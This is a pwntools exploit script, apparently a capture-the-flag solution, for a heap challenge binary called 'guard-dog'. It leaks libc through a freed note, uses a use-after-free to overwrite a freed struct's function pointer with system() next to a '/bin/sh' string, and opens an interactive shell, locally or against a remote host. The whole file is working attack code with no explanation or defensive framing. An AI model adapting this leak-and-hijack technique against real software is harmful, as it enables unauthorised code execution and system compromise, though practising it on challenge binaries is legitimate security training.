#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./guard-dog', checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
libc = ELF('./libc-2.31.so', checksec=False)


def start(gdbscript=None):
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    if args.GDB:
        return gdb.debug([elf.path], gdbscript=gdbscript or '', aslr=False)
    return process([elf.path])


def menu(p, choice):
    p.sendlineafter(b'> ', str(choice).encode())


def adopt(p, kennel, name):
    menu(p, 1)
    p.sendlineafter(b'): ', str(kennel).encode())
    p.sendafter(b'name: ', name.ljust(0x18, b'\x00'))
    p.recvuntil(b'adopted a good dog in kennel')
    p.recvline()


def command(p, kennel):
    menu(p, 2)
    p.sendlineafter(b'kennel: ', str(kennel).encode())


def release(p, kennel):
    menu(p, 3)
    p.sendlineafter(b'kennel: ', str(kennel).encode())
    p.recvline()


def file_note(p, slot, size, data):
    menu(p, 4)
    p.sendlineafter(b'): ', str(slot).encode())
    p.sendlineafter(b'size: ', str(size).encode())
    p.sendafter(b'contents: ', data.ljust(size, b'\x00'))
    p.recvuntil(b'note filed in slot')
    p.recvline()


def read_note(p, slot, size):
    menu(p, 5)
    p.sendlineafter(b'note slot: ', str(slot).encode())
    p.recvuntil(b'contents: ')
    return p.recvn(size)


def shred(p, slot):
    menu(p, 6)
    p.sendlineafter(b'note slot: ', str(slot).encode())
    p.recvline()


if __name__ == '__main__':
    p = start('continue')

    file_note(p, 0, 0x500, b'A')
    file_note(p, 1, 0x20, b'B')
    shred(p, 0)

    leak = u64(read_note(p, 0, 0x500)[:8])
    main_arena = libc.sym['__malloc_hook'] + 0x10
    libc.address = leak - (main_arena + 96)
    log.success('libc base: %#x', libc.address)
    log.info('system:    %#x', libc.sym.system)
    assert libc.address & 0xfff == 0, 'leak offset wrong'

    adopt(p, 0, b'/bin/sh\x00')
    release(p, 0)
    file_note(p, 2, 0x20,
              b'/bin/sh\x00' + b'\x00' * 0x10 + p64(libc.sym.system))

    chunk = read_note(p, 2, 0x20)
    log.info('fnptr: %#x  want %#x', u64(chunk[0x18:0x20]), libc.sym.system)

    command(p, 0)

    p.interactive()
